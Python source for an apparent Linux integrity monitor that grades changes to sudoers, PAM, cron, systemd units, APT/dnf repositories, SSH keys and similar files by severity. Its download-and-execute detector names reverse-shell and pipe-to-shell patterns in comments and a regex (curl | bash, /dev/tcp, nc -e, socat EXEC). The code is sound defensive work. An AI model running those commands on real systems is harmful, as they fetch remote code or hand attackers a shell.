        bad = [i for i in added if _ENV_DANGER.search(str(i))]
        if bad:
            return Change("crit", tr("every login now gets this environment (a library or code injected into every "
                                     "program): {items}", items=_short(bad)), added, removed)
        if added:
            return Change("med", tr("login environment changed: {items}", items=_short(added)), added, removed)
        return Change("low", tr("login environment lost entries: {items}", items=_short(removed)), added, removed)
    if group == "polkit":
        yes = [i for i in added if _POLKIT_YES.search(str(i))]
        if yes:
            return Change("crit", tr("a polkit rule grants privileges without a password: {items}", items=_short(yes)),
                          added, removed)
        if added:
            return Change("high", tr("polkit rules changed (who may do what as root): {items}", items=_short(added)),
                          added, removed)
        return Change("med", tr("polkit rules lost entries: {items}", items=_short(removed)), added, removed)
    if group in ("boot", "boot_menu"):
        bad = _new_options(_boot_danger, added, removed, group == "boot_menu")
        if bad:
            return Change("crit", tr("the kernel boots with an option that bypasses or switches off a defense: {items}",
                                     items=_short(bad)), added, removed)
        if group == "boot_menu":
            if odd := _new_options(lambda line: set(_PREEMPT.findall(line)), added, removed, True):
                return Change("med", tr("the kernel boots with another way of sharing the processor: {items}", items=_short(odd)), added, removed)
            return None   # grub.cfg lo regenera update-grub: sin una opción peligrosa, no es noticia
        if added:
            return Change("high", tr("how the system boots changed: {items}", items=_short(added)), added, removed)
        return Change("low", tr("boot configuration lost entries: {items}", items=_short(removed)), added, removed)
    if group == "sysctl_conf":
        from arx.modules import sysctls
        got = sysctls.boot_change(added, removed)
        return Change(*got, added, removed) if got else None
    if group == "fstab":
        weak = [i for i in added if _FSTAB_WEAK.search(str(i))]
        lost = [i for i in removed if re.search(r"\b(?:noexec|nosuid|nodev)\b", str(i))
                and not any(str(i).split()[:2] == str(a).split()[:2] and re.search(r"\bnoexec\b", str(a)) for a in added)]
        if weak or lost:
            return Change("high", tr("mounts changed so that a temporary place runs programs again, or a bind mount "
                                     "covers a system path: {items}", items=_short(weak or lost)), added, removed)
        return Change("med", tr("mounts changed: {items}", items=_short(added or removed)), added, removed)
    if group == "gitconfig":
        risky = [i for i in added if git_runs(str(i))]
        if risky:
            return Change("high", tr("git will run a command chosen in this file (hooks, fsmonitor, ssh, aliases with "
                                     "!): {items}", items=_short(risky)), added, removed)
        inc = [i for i in added if _GIT_INCLUDE.match(str(i))]
        if inc:
            return Change("med", tr("git now also reads another file (it is watched too): {items}", items=_short(inc)),
                          added, removed)
        return Change("low", tr("git configuration changed: {items}", items=_short(added or removed)), added, removed)
    if group == "net_ifupdown":
        cmds = [i for i in added if str(i).startswith("run: ")]
        if cmds:
            return Change("high", tr("new line in a file that {what}: {items}",
                                     what=tr("runs as root at every network event"), items=_short(cmds)),
                          added, removed)
        src = [i for i in added if str(i).split()[:1] in (["source"], ["source-directory"])]
        if src:
            return Change("med", tr("the network configuration now reads other files: {items}", items=_short(src)),
                          added, removed)
        if added or removed:
            return Change("low", tr("network interfaces changed: {items}", items=_short(added or removed)), added,
                          removed)
        return None
    return None


def analyze(group: str, text, deb822: bool = False) -> Parsed:
    """Analizador del grupo; los grupos sin significado propio (claves APT) se comparan por contenido."""
    if group == "apt_sources":
        return apt_sources(text, deb822)
    if group in ("sudoers", "sudoers_d"):
        return lines(text, sudoers=True)
    if group in ("boot", "boot_menu"):
        return boot_lines(text)
    if group == "logrotate":
        return logrotate_lines(text)
    fn = _ANALYZERS.get(group)
    if fn is None:  # sin significado propio (claves APT, a menudo binarias): por contenido
        data = text if isinstance(text, bytes) else str(text).encode("utf-8", "backslashreplace")
        if len(data) > MAX_TEXT:
            return Parsed(False, None, "too large")
        return Parsed(True, (hashlib.sha256(data).hexdigest(),))
    return fn(text)


def _diff(before: Parsed | None, after: Parsed | None) -> tuple[tuple, tuple]:
    a = set(after.canon) if after and after.ok else set()
    b = set(before.canon) if before and before.ok else set()
    return tuple(sorted(a - b, key=repr)), tuple(sorted(b - a, key=repr))


# Una línea que trae código de la red (o lo desempaqueta) y lo ejecuta, o abre un canal hacia fuera: lo que deja un
# bot en cron (servidor de pruebas, B83: `curl -s <IP>/.x/black3 | bash` cada 30 min). Ningún administrador programa
# eso: lo que instala un paquete va por el gestor de paquetes, no por una tubería a un intérprete.
_FETCH = r"(?:curl|wget|fetch|lwp-download|lwp-request|GET|tftp|ftp|python3?\s+-c\s+\S*urllib|busybox\s+wget)"
_SHELLS = r"(?:sudo\s+)?(?:/\S*/)?(?:ba|da|z|k|c|tc|fi)?sh\b|(?:/\S*/)?(?:python[0-9.]*|perl|php|ruby|node)\b"
_DOWNLOAD_EXEC_RE = re.compile(
    rf"\b{_FETCH}\b[^|;&]*\|\s*(?:{_SHELLS})"                          # curl … | bash
    rf"|(?:{_SHELLS})\s+(?:-c\s+)?[\"']?\s*[<$]\(\s*{_FETCH}\b"          # bash <(curl …), bash -c "$(curl …)"
    r"|\bbase64\s+(?:-d|--decode|-D)\b[^|;&]*\|\s*(?:" + _SHELLS + r")"  # echo … | base64 -d | sh
    r"|/dev/(?:tcp|udp)/"                                                 # bash -i >& /dev/tcp/…
    r"|\b(?:nc|ncat|netcat)\b[^|;&]*\s-[ce]\s"                            # nc … -e /bin/sh
    r"|\bsocat\b[^|;&]*\b(?:EXEC|SYSTEM):"                                # socat TCP:…:4444 EXEC:/bin/sh
    r"|\|\s*(?:/\S*/)?(?:ba|da|z)?sh\s+-i\b"                               # mkfifo f; cat f | sh -i 2>&1 | nc …
    r"|\b(?:python[0-9.]*|perl|ruby|php)\s+-[cer]\s+.*\bsocket\b", re.I)   # python -c 'import socket,pty…'


def download_exec(items) -> list:
    """Las líneas añadidas que bajan código y lo ejecutan (o abren un canal de vuelta)."""
    out = []
    for i in items or ():
        # unidad: [Service] ExecStart= (el analizador guarda las claves en minúsculas: con «Exec» no casaba nunca y un
        # ExecStart que baja y ejecuta código pasaba por un cambio normal de unidad)
        text = i if isinstance(i, str) else (i[2] if isinstance(i, tuple) and len(i) == 3 and
                                             str(i[1]).lower().startswith("exec") else None)
        if isinstance(text, str) and _DOWNLOAD_EXEC_RE.search(text):
            out.append(i)
    return out


def _short(items, n: int = 3) -> str:
    def one(x):
        if isinstance(x, tuple):
            if len(x) == 8:   # repo
                return f"{x[0]} {x[1]} {x[2]}"
            if len(x) == 4 and x[0] == "key":
                return f"{x[1]} {x[2]}"
            if len(x) == 3:   # unidad
                return f"[{x[0]}] {x[1]}={x[2][:60]}"
            if len(x) == 2:
                return f"{x[0]}={x[1][:60]}"
        return str(x)[:80]
    shown = ", ".join(one(x) for x in list(items)[:n])
    return shown + (f" (+{len(items) - n})" if len(items) > n else "")


_NO_LOGIN = ("nologin", "false")   # el programa de una cuenta con la que nadie entra


def service_accounts(added, removed, before: Parsed | None, after: Parsed | None) -> bool:
    """¿Lo que cambia en /etc/passwd son solo cuentas de servicio nuevas, como las que crea un paquete al instalarse?
    Todas las líneas son añadidas; cada una, de una cuenta que no estaba, con número y grupo propios de un servicio
    (ni el de root ni uno que ya tuviera otra cuenta) y sin programa con el que entrar. Lo demás es un cambio de cuentas
    como cualquiera. Lo que cada cuenta nueva puede hacer lo mira aparte users.py, por sus grupos y por sudo."""
    if not added or removed or before is None or after is None:
        return False
    try:
        old = [str(line).split(":") for line in before.canon or ()]
        names, uids = {f[0] for f in old}, {f[2] for f in old if len(f) > 2}
        for line in added:
            f = str(line).split(":")
            if len(f) != 7 or not f[0] or f[0][0] in "+-" or f[0] in names or f[2] in uids:
                return False
            if not (f[2].isascii() and f[2].isdigit() and f[3].isascii() and f[3].isdigit()):
                return False
            if not (0 < int(f[2]) < 1000 and int(f[3]) >= 100) or f[6].rsplit("/", 1)[-1] not in _NO_LOGIN:
                return False
            names.add(f[0])
            uids.add(f[2])
    except (TypeError, ValueError):
        return False
    return True


def classify(group: str, before: Parsed | None, after: Parsed | None) -> Change | None:
    """¿Cambió lo que el sistema hará? None si no. `before`/`after` None = el fichero no existía."""
    if after is not None and not after.ok:
        if before is not None and not before.ok:
            return None  # seguía ilegible igual: lo decide el hash crudo del llamador
        return Change("high", tr("the file can no longer be understood ({why}): review it by hand",
                                 why=after.reason))
    added, removed = _diff(before, after)
    # descargar y ejecutar plantado es crítico en cualquier sitio que ejecute órdenes, antes de la gradación de cada grupo
    # (rc7: en una unidad de systemd la rama propia lo dejaba en «alto»)
    if group in _RUNS_COMMANDS and download_exec(added):
        return Change("crit", tr("a command that downloads code and runs it (or opens a channel out) was planted: "
                                 "{items}", items=_short(download_exec(added))), added, removed)
    if not added and not removed:
        if before is not None and before.ok and after is not None and before.canon != after.canon:
            sev = "high" if group in ("sudoers", "sudoers_d") else "med"
            return Change(sev, tr("the order of entries changed"))
        return None
    if group == "rpm_repos":
        unsigned = [r for r in added if _dnf_repo_unsigned(r)]
        if unsigned:
            return Change("crit", tr("dnf repository without signature check: {repos}",
                                     repos=", ".join(r[1] for r in unsigned[:3])), added, removed)
        new = {r[1] for r in added if r[3]} - {r[1] for r in removed}
        if new:
            # como en APT: lo que llegue firmado de un repositorio nuevo pasaría por bueno
            return Change("crit", tr("new dnf repository: {repos}", repos=", ".join(sorted(new)[:3])), added, removed)
        if added:
            return Change("med", tr("dnf repository options changed: {repos}",
                                    repos=", ".join(sorted({r[1] for r in added})[:3])), added, removed)
        return Change("low", tr("dnf repository removed: {repos}", repos=", ".join(r[1] for r in removed[:3])),
                      added, removed)
    if group == "dnf_conf":
        weak = [k for k, v in added if k.endswith(("gpgcheck", "sslverify", "localpkg_gpgcheck", "repo_gpgcheck"))
                and v.lower() in ("0", "false", "no", "off")]
        if weak:
            return Change("crit", tr("dnf stops checking signatures: {opts}", opts=", ".join(weak[:3])), added,
                          removed)
        return Change("med", tr("dnf configuration changed: {opts}", opts=_short(added or removed)), added, removed)
    if group == "apt_sources":
        risky = [r for r in added if _repo_risky(r)]
        if risky:
            return Change("crit", tr("APT repository without signature check: {repos}", repos=_short(risky)),
                          added, removed)
        if added:
            new_uris = {r[1] for r in added} - {r[1] for r in removed}
            if new_uris:
                # La prueba de procedencia confía en lo que llega firmado de un repositorio: uno nuevo es una
                # fuente de confianza nueva, la vía de entrada de un paquete envenenado que pasaría por bueno.
                unsigned = [r for r in added if not r[4]]
                if unsigned:
                    return Change("crit", tr("new APT repository, accepted with any key the system trusts: {repos}",
                                             repos=_short(unsigned)), added, removed)
                return Change("crit", tr("new APT repository: {repos}", repos=_short(added)), added, removed)
            return Change("med", tr("APT repository options changed: {repos}", repos=_short(added)), added, removed)
        return Change("low", tr("APT repository removed: {repos}", repos=_short(removed)), added, removed)
    if group == "apt_conf":
        if all(k in _KEEPS for k, _ in added + removed):
            return None   # solo qué paquetes no sugiere quitar `apt autoremove`: postgresql lo escribe al instalarse
        risks = {i: _conf_risk(i) for i in added}
        for sev in ("crit", "high", "med"):
            hit = [i for i, r in risks.items() if r == sev]
            if hit and sev == "crit":
                return Change("crit", tr("APT setting that runs commands or skips signatures: {items}",
                                         items=_short(hit)), added, removed)
            if hit:
                return Change(sev, tr("APT setting that changes how packages are installed: {items}",
                                      items=_short(hit)), added, removed)
        return Change("low", tr("APT setting changed: {items}", items=_short(added or removed)), added, removed)
    if group in ("systemd", "unit_files"):
        if after is None:
            return Change("med", tr("systemd unit removed"), added, removed)
        if before is None:  # una unidad o un drop-in nuevos: candidatos a persistencia aunque no lleven Exec*
            return Change("high", tr("new systemd unit or drop-in: {items}", items=_short(added)), added, removed)
        sens = [i for i in added if _unit_sensitive(i)] + [i for i in removed if _unit_sensitive(i)]
        if sens:
            return Change("high", tr("what systemd runs changed: {items}", items=_short(sens)), added, removed)
        return Change("med", tr("systemd setting changed: {items}", items=_short(added or removed)), added, removed)
    if group == "systemd_user":  # como systemd, pero corre como la cuenta (con linger, sin que nadie entre)
        if after is None:
            return Change("low", tr("user systemd unit removed"), added, removed)
        if before is None:
            return Change("high", tr("new user systemd unit or drop-in: {items}", items=_short(added)), added, removed)
        sens = [i for i in added if _unit_sensitive(i)] + [i for i in removed if _unit_sensitive(i)]
        return Change("high" if sens else "med", tr("what a user systemd unit runs changed: {items}",
                                                     items=_short(sens or added or removed)), added, removed)
    if group == "sshd_config":
        if added:
            sev = max((_sshd_risk(" ".join(i) if isinstance(i, tuple) else str(i)) for i in added),
                      key=("med", "high", "crit").index)
            return Change(sev, tr("SSH server setting changed: {items}", items=_short(added)), added, removed)
        return Change("med", tr("SSH server setting removed: {items}", items=_short(removed)), added, removed)
    if group == "pam":
        if added:
            sev = max((_pam_risk(str(i)) for i in added), key=("med", "high", "crit").index)
            return Change(sev, tr("how the system authenticates changed (PAM): {items}", items=_short(added)),
                          added, removed)
        return Change("high", tr("PAM lost entries: {items}", items=_short(removed)), added, removed)
    if group in ("pam_modules", "pam_modules_local"):
        if before is None:
            return Change("crit", tr("new PAM module (code that runs at every authentication)"), added, removed)
        if after is None:
            return Change("med", tr("PAM module removed"), added, removed)
        return Change("crit", tr("PAM module replaced (code that runs at every authentication)"), added, removed)
    if group == "kmod_conf":
        if added:
            cmd = [i for i in added if str(i).lower().startswith(("install ", "remove "))]
            if cmd:
                return Change("crit", tr("a command runs when a kernel module loads: {items}", items=_short(cmd)),
                              added, removed)
            return Change("high", tr("kernel module settings changed (loaded at boot?): {items}", items=_short(added)),
                          added, removed)
        return Change("low", tr("kernel module setting removed: {items}", items=_short(removed)), added, removed)
    if group == "udev":
        if added:
            runs = [i for i in added if re.search(r"\b(RUN|PROGRAM|IMPORT\{program\})", str(i))]
            return Change("high" if runs else "med", tr("device rule changed{runs}: {items}",
                          runs=tr(" (runs a command)") if runs else "", items=_short(runs or added)), added, removed)
        return Change("low", tr("device rule removed: {items}", items=_short(removed)), added, removed)
    if group in ("at_jobs", "anacron"):
        if added:
            return Change("high", tr("new scheduled command: {items}", items=_short(added)), added, removed)
        return Change("low", tr("scheduled command removed: {items}", items=_short(removed)), added, removed)
    if group in ("motd", "initramfs", "nss", "user_shell_init", "hosts"):
        what = {"motd": tr("runs as root at every login"), "initramfs": tr("runs at early boot, before the system"),
                "nss": tr("decides where the system looks up accounts and hosts"),
                "user_shell_init": tr("runs in that user's login shell"),
                "hosts": tr("decides where host names point")}[group]
        sev = {"motd": "high", "initramfs": "high", "nss": "high", "user_shell_init": "med", "hosts": "med"}[group]
        if added:
            return Change(sev, tr("new line in a file that {what}: {items}", what=what, items=_short(added)),
                          added, removed)
        return Change("low", tr("line removed from a file that {what}: {items}", what=what, items=_short(removed)),
                      added, removed)
    if group in ("authorized_keys_root", "authorized_keys_users"):
        new_keys = [k for k in added if k[0] == "key"]
        changed_opts = {k[2] for k in new_keys} & {k[2] for k in removed if k[0] == "key"}
        if new_keys and not changed_opts:
            sev = "crit" if group == "authorized_keys_root" else "high"
            return Change(sev, tr("new SSH key accepted: {keys}", keys=_short(new_keys)), added, removed)
        if new_keys:
            return Change("high", tr("SSH key options changed: {keys}", keys=_short(new_keys)), added, removed)
        if added:  # sshd no la toma por clave, pero en el fichero de root nada debería aparecer sin más
            return Change("high" if group == "authorized_keys_root" else "med",
                          tr("unrecognized line in authorized_keys"), added, removed)
        return Change("low", tr("SSH key removed: {keys}", keys=_short(removed)), added, removed)
    if group == "ssh_ca":  # las CA de certificados de usuario (y los principales que les permite sshd)
        new_cas = [k for k in added if k[0] == "key"]
        if new_cas:  # quien tenga esa CA firma un certificado para entrar como cualquiera
            return Change("crit", tr("new SSH certificate authority trusted: {keys}", keys=_short(new_cas)),
                          added, removed)
        if added:  # un principal nuevo deja entrar con certificados que antes no valían para esa cuenta
            return Change("high", tr("new line in the SSH certificate authority files (principals?): {items}",
                                     items=_short(added)), added, removed)
        return Change("low", tr("SSH certificate authority removed: {keys}", keys=_short(removed)), added, removed)
    if group in ("sudoers", "sudoers_d", "ld_preload"):
        if added:
            return Change("crit", tr("{group} grants something new: {items}", group=group, items=_short(added)),
                          added, removed)
        return Change("med", tr("{group} lost entries: {items}", group=group, items=_short(removed)), added, removed)
    if group in ("cron", "cron_spool"):
        if added:
            return Change("high", tr("new scheduled command: {items}", items=_short(added)), added, removed)
        return Change("low", tr("scheduled command removed: {items}", items=_short(removed)), added, removed)
    if group in ("rc_local", "shell_init", "ld_conf"):
        what = {"rc_local": tr("runs as root at every boot"), "shell_init": tr("runs in every login shell"),
                "ld_conf": tr("changes where every program loads its libraries from")}[group]
        if added:
            return Change("high", tr("new line in a file that {what}: {items}", what=what, items=_short(added)),
                          added, removed)
        return Change("low", tr("line removed from a file that {what}: {items}", what=what, items=_short(removed)),
                      added, removed)
    if group == "audit_conf":
        blind = _audit_blinding(added, after)
        if blind:
            return Change("high", tr("auditd: a change that can blind it or runs a program with every event: {items}",
                                     items=_short(blind)), added, removed)
        if added:
            return Change("med", tr("auditd configuration changed: {items}", items=_short(added)), added, removed)
        return Change("med", tr("auditd rules or settings removed (it sees less): {items}", items=_short(removed)),
                      added, removed)
    got = _classify_0_1_2(group, added, removed)   # 0.1.2 · cobertura-red (06-H9)
    if got is not None or group in ("boot_menu", "sysctl_conf"):   # de estos, solo lo que dice esa función es noticia
        return got
    if group == "passwd":
        if service_accounts(added, removed, before, after):
            return Change("med", tr("new service accounts that cannot log in: {items}", items=_short(added)),
                          added, removed)
        return Change("high" if added else "med", tr("accounts changed: {items}", items=_short(added or removed)),
                      added, removed)
    if group == "apt_keys":
        if added:
            return Change("crit", tr("new APT signing key"), added, removed)
        return Change("low", tr("APT signing key removed"), added, removed)
    return Change("high", tr("{group} changed", group=group), added, removed)
